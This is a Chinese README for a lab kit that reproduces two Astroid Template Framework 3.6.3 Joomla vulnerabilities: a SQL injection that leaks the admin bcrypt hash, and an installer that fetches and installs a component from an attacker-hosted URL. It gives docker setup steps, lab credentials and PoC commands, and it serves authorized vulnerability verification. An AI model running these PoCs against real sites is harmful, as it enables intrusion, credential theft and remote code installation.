# Astroid Template Framework 3.6.3（Joomla 扩展）漏洞复现交付（CVE-2026-154612 / CVE-2026-154611）

本目录是 **Astroid Template Framework 3.6.3**（Joomla 扩展 `plg_astroid` + `librarie astroid` + `mod_astroid_layout`）
两条 HIGH 漏洞的可复现环境 + 证据。每条结论写在 `REPORT-<ID>.md`，本文件只做导航。

- **CVE-2026-154612**（CVSS 8.6 / CWE-89）：Dynamic Content 布局 SQL 注入；同时 `mod_astroid_layout` 的布局
  可在没有 manage templates 权限时被保存。
- **CVE-2026-154611**（CVSS 8.6 / CWE-862）：模板安装器（`com_ajax&astroid=installTemplate`）接受任意下载 URL 与
  任意扩展类型，仅需 manage templates 权限。

两条均在 4.0.0 修复，本镜像同时提供 3.6.3（目标）与 4.0.0（修复对照）。

## 目录

| 路径 | 说明 |
|---|---|
| `astroid_3.6.3.tar` | 镜像 tar（1.1GB，`docker load -i` 导入） |
| `MANIFEST.json` | 交付契约（镜像 digest、tar sha256/字节数、两条 CVE 结论、nonce、pcap） |
| `REPORT-CVE-2026-154612.md` / `REPORT-CVE-2026-154611.md` | 逐条复现报告（结论 **PASS**，含判定依据、对照、边界） |
| `poc/cve-2026-154612.py` / `poc/cve-2026-154611.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: ...`） |
| `evidence/CVE-2026-154612.pcap`（263 帧）/ `evidence/CVE-2026-154611.pcap`（206 帧） | 真实抓包（含本次 nonce） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-154612-nvd-candidates.md` | NVD/CVE.org 关键词扩展检索候选记录（含复现结果） |

复现状态：

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154612 | PASS | 263 | evidence/CVE-2026-154612.pcap | poc/cve-2026-154612.py | REPORT-CVE-2026-154612.md | as moduleedit (com_templates 403) saved mod_astroid_layout via com_modules module.save with dynamic-content alias injection; GET / rendered the Joomla admin bcrypt hash $2y$10$GWbHdJowf2qK8XQ7UWTe9uHisWOPh7svIn4csQmkqdhYvUe4e3vXm; patched 4.0.0 stored no layout and leaked nothing |
| CVE-2026-154611 | PASS | 206 | evidence/CVE-2026-154611.pcap | poc/cve-2026-154611.py | REPORT-CVE-2026-154611.md | as tplmgr (com_installer 403, com_templates 200) POST com_ajax&astroid=installTemplate with url=http://172.17.0.1:39723/com_astroidpoc.zip answered status=success; the target downloaded the attacker zip and the installed component /components/com_astroidpoc/astroidpoc.php echoed the nonce; patched 4.0.0 refused and installed nothing |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像

- 导入（校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，没有伴生 `.tar.sha256`）：
  ```bash
  sha256sum *.tar          # 应为 df7020b1f07dad12c100d65b08fca9daad812b64507d60cdb9fd6f5319a9a4dd
  stat -c%s *.tar          # 应为 1138514432
  docker load -i *.tar
  docker images            # 查导入后的镜像名：astroid:3.6.3
  ```
  镜像 tag 为 `astroid:3.6.3`（构建时也按内部约定打了 `<prefix>/astroid:3.6.3` 的本地 tag，两者 digest 相同；
  `<prefix>` 见 `config.json` 的 `image_prefix`）。镜像 digest：
  `sha256:35919400845191c5bf969514b1024fbb6f51ea0133f6c3fed0d3504da007b7b6`。
- 内容：debian:bookworm-slim + apache2 2.4.72 + PHP 8.2 + MariaDB 10.11；Joomla 5.4.12 官方完整包；
  Astroid Framework 3.6.3（官方发布包 `astroid-framework-3.6.3.zip`）与 4.0.0（官方发布包，修复对照）；
  免费模板 `astroid_three`（github.com/templaza/astroid_three）；`plg_astroidpro`（见下）。数据库随镜像落盘。
- 两个站点（同一镜像、两个 Apache 监听）：

  | 容器端口 | DocumentRoot | Astroid | 用途 |
  |---|---|---|---|
  | 80 | `/var/www/html` | **3.6.3** | 受害目标 |
  | 8080 | `/var/www/html-fixed` | **4.0.0** | 修复版对照 |

- 启动（建议只绑 127.0.0.1；端口可自选）：
  ```bash
  docker run -d --name astroid-lab -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 astroid:3.6.3
  ```
  启动后约 10 秒可用（entrypoint 先起 MariaDB 并等就绪，再起 Apache）。容器内不申请任何特权，
  不需要 `--privileged` / `--network host` / 额外 `--cap-add`。抓包用宿主机 `dumpcap`。
- 默认凭据（实验用，**弱口令**，严禁原样用于任何对外/不可信环境）：
  - Joomla 超级管理员：`admin` / `JoomlaAdmin#2026`（后台 `/administrator/`）
  - 漏洞触发账号（窄权限，LAB 专用）：
    - `moduleedit` / `ModEdit#2026` —— `com_modules` 管理/编辑，**无** `com_templates` manage（用于 CVE-2026-154612）
    - `tplmgr` / `TplMgr#2026` —— `com_templates` manage，**无** `com_installer` manage（用于 CVE-2026-154611）
  - 数据库：库 `joomla`（对照站 `joomla_fixed`），用户 `joomla` / `JoomlaLab2026`（仅 127.0.0.1）

### 重要：Astroid Pro 依赖（CVE-2026-154612）

免费 framework 的 Dynamic Content 渲染被 `Astroid\Helper\Helper::isPro()`（`defined('ASTROID_PRO')`）门控，
该常量由付费的 **Astroid Pro 插件**（官方下载需登录，无法取得）定义。为让该路径可达，本 lab 安装了一个自写的
极小替身插件 `plg_astroidpro`（仅 `define('ASTROID_PRO','1.3.1')` 与 `ASTROID_PRO_PATH`，**不改 framework 代码**）。
**未装 Astroid Pro（或等价常量）的纯免费版下，CVE-2026-154612 经 Dynamic Content 路径不可达。**
CVE-2026-154611 不依赖该常量。详见两份报告的「前置条件与边界」。

## 一键验证

```bash
# 1) 起环境（干净状态；两条 PoC 都会改目标站状态，重跑前请重建容器）
docker rm -f astroid-lab 2>/dev/null
docker run -d --name astroid-lab -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 astroid:3.6.3
sleep 12
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18180/   # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18181/   # 200

# 2) CVE-2026-154612（后台用户 moduleedit 保存布局 → 前台首页泄漏管理员 bcrypt 哈希）
python3 poc/cve-2026-154612.py --target http://127.0.0.1:18180 --control http://127.0.0.1:18181

# 3) CVE-2026-154611（后台用户 tplmgr 从攻击者 URL 安装任意组件 → 组件代码回显 nonce）
#    PoC 自己起攻击者 HTTP 服务器（默认通过 docker 网关 172.17.0.1 被容器访问）
python3 poc/cve-2026-154611.py --target http://127.0.0.1:18180 --control http://127.0.0.1:18181
```

带 nonce 绑定与抓包的严格复现（在交付目录里跑；需要本机 `dumpcap`；每条前重建容器）：

```bash
docker rm -f astroid-lab 2>/dev/null
docker run -d --name astroid-lab -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 astroid:3.6.3 && sleep 12
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154612.py --cve CVE-2026-154612 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181" --iface lo --force --update-manifest

docker rm -f astroid-lab 2>/dev/null
docker run -d --name astroid-lab -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 astroid:3.6.3 && sleep 12
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154611.py --cve CVE-2026-154611 \
    --target http://127.0.0.1:18180 --project . \
    --capture-filter "tcp port 18180 or tcp port 18181" --iface lo --update-manifest
```

说明：CVE-2026-154611 的 PoC 在宿主机 `0.0.0.0:<临时端口>` 提供 payload zip，容器经 docker bridge 网关
`172.17.0.1` 下载；若你的 docker 网关不是 `172.17.0.1`，加 `--attacker-host <网关IP>`（或 `--attacker-port <端口>`）。
该下载流量走 `docker0`，不在 `lo` 抓包内；PoC 通过「攻击者服务器命中记录 + 组件安装后可访问」断言。

## 已知现象 / 边界

- 重跑同一条 PoC 前需重建容器：CVE-2026-154612 的布局写盘、CVE-2026-154611 的组件安装都会留在目标站状态里
  （PoC 的基线断言要求「攻击前无泄漏 / 组件不存在」）。
- 两条漏洞均只在 **3.6.3** 上验证（对照 4.0.0）；未验证修复前的版本下限（3.1.2 / 3.2.0）。
- CVE-2026-154612 依赖 Astroid Pro 常量（见上）；本 PoC 用结果回显（别名注入），未测盲注。
- CVE-2026-154611 只实测了「组件」类型 payload（`com_astroidpoc`）；同代码路径亦可用于其它扩展类型。
- 自动扩展检索（`docs/CVE-2026-154612-nvd-candidates.md`）：通道 `cveorg`（NVD 不可达），`selected=0`；
  同产品 XSS 系列候选（CVE-2026-154644/154645/154646/154648 等）被自动判 `version-mismatch`，未人工复现。
- 详细边界见两份报告 §7。

## 安全声明

- 本交付仅用于已授权环境的漏洞复现与验证。镜像内为弱口令与实验配置，**严禁**接入公网或不可信网络。
- 容器运行时映射端口请只绑定 `127.0.0.1`；不要使用 `--privileged` / `--network host`。
